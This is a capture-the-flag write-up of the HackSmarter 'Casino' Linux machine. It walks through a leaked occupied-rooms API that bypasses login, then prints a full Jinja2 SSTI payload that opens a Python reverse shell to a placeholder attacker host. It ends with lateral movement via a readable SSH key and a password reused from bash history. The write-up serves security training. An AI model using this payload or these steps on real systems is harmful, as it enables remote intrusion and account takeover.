---
title: "HackSmarter: Casino"
categories: ctf
tags: [linux, flask, python, ssti, jinja2, lateral-movement]
ctf:
  platform: HackSmarter
  machine: Casino
  os: Linux
  foothold: Jinja2 SSTI in the profile name field for RCE as www-data
  privesc: lateral movement to george via a readable SSH key, then to david via password reuse
---

{% raw %}
Casino is a Flask captive-portal application for a luxury resort. A broken client-side script in the login page points to an internal "occupied rooms" API that leaks valid guest last names and room numbers, bypassing the login. The dashboard reflects a user-controlled display name into a Jinja2 template, giving server-side template injection and a reverse shell as www-data. From there a world-readable SSH key lets us move to george, and reused credentials from george's bash history let us become david.

* TOC
{:toc}

## Objective

Las Vegas is gearing up for a cybersecurity conference, and we have been hired to conduct a penetration test against one of the casinos. The client, Hack Smarter World, is a luxury resort where many attendees will be staying. The objective is to identify all vulnerabilities and, if possible, elevate privileges to root.

## Initial access

An initial Nmap scan reveals three open ports: SSH on 22, HTTP on 80, and a second SSH on 2222.

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
80/tcp   open  http    Werkzeug httpd 3.1.8 (Python 3.10.18)
|_http-server-header: Werkzeug/3.1.8 Python/3.10.18
| http-title: Hack Smarter World - Guest WiFi & Portal
|_Requested resource was /login
2222/tcp open  ssh     OpenSSH 8.4p1 Debian 5+deb11u7 (protocol 2.0)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Without credentials there is little to do beyond the captive-portal website.

### Hack Smarter World

Before exploring the site, Wappalyzer is a quick way to fingerprint the stack. It shows the site is running Flask.

![wappalyzer shows flask](/assets/img/hacksmarter-casino/01.png)

Flask is a lightweight Python web framework providing routing, request handling and **template rendering**, the last of these through the Jinja2 templating engine, which embeds Python-like expressions, variables and control structures. Flask applications are a common source of server-side template injection (SSTI) through Jinja2, so we file this away for later.

The portal greets us with a resort network login that requires a valid guest last name and room number.

![resort network login](/assets/img/hacksmarter-casino/02.png)

Random combinations return an error message.

![login error message](/assets/img/hacksmarter-casino/03.png)

With little to go on, the logical next steps are directory and vhost brute-forcing with ffuf or dirbuster, reviewing the login page source for inline scripts, and checking `robots.txt` for disallowed endpoints that might point to admin or other sensitive paths.

### Source inspection

Viewing the page source and scrolling down reveals an improperly implemented script.

![broken inline script in page source](/assets/img/hacksmarter-casino/04.png)

The developer misplaced a `>` on this line, so the script never runs. That is worth investigating further.

#### Digging into app.min.js

Navigating to the script, we find a commented-out `.js.map` reference.

![commented js.map reference](/assets/img/hacksmarter-casino/05.png)

Following it uncovers an internal API endpoint used by front-desk employees to see which rooms are booked.

![internal occupied-rooms api endpoint](/assets/img/hacksmarter-casino/06.png)

#### Occupied rooms API

Requesting the occupied-rooms endpoint with curl returns every occupied room with its last name and room number.

![curl output of occupied rooms](/assets/img/hacksmarter-casino/07.png)

Any of these last-name and room-number pairs will log us in, so we take our pick.

## Exploitation

We now have access to the dashboard. Given Flask and the potential for SSTI, it is worth spending time looking for injectable vectors such as name reflections and unsanitized, user-controlled input fields.

![guest dashboard](/assets/img/hacksmarter-casino/08.png)

PortSwigger's SSTI documentation is a good reference for the methodology.

![portswigger ssti reference](/assets/img/hacksmarter-casino/09.png)

We capture the update-profile-name request and send it to Caido's Replay to identify the template engine.

![profile update request in caido replay](/assets/img/hacksmarter-casino/10.png)

It is Jinja2. With that confirmed, we move to remote code execution. The following payload in the `display_name` field returns a reverse shell:

```python
{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"x.x.x.x\",PORT));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\", \"-i\"]);'")}}{%endif%}{% endfor %}
```

## Pivoting from www-data

The website directories hold nothing useful, so we check `/home`, which has two users: george and david.

![home directory listing](/assets/img/hacksmarter-casino/11.png)

David's home directory is empty.

![david home directory empty](/assets/img/hacksmarter-casino/12.png)

### George's home

![george home directory](/assets/img/hacksmarter-casino/13.png)

Because of misconfigured permissions, george's `.ssh` directory is readable by the web user. This lets us move laterally to a more privileged account and grab the user flag.

- `www-data` can read george's private SSH key directly.
- Save it locally and SSH in as george.
- George's `.bash_history` is also readable, which chains into the next user.

![george ssh key and bash history](/assets/img/hacksmarter-casino/14.png)

Reusing a credential from george's history with `su david` works.

![su to david](/assets/img/hacksmarter-casino/15.png)

David has no sudo rights, but he is a member of the `adm` group, which on Debian and Ubuntu grants read access to system logs.

We head to `/var/log` to look for sensitive information.

![reading /var/log as david](/assets/img/hacksmarter-casino/16.png)

## References

- [PortSwigger: Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
- [HackTricks: Jinja2 SSTI](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection/jinja2-ssti)
- [HackTricks: Linux privilege escalation](https://book.hacktricks.xyz/linux-hardening/privilege-escalation)

{% endraw %}
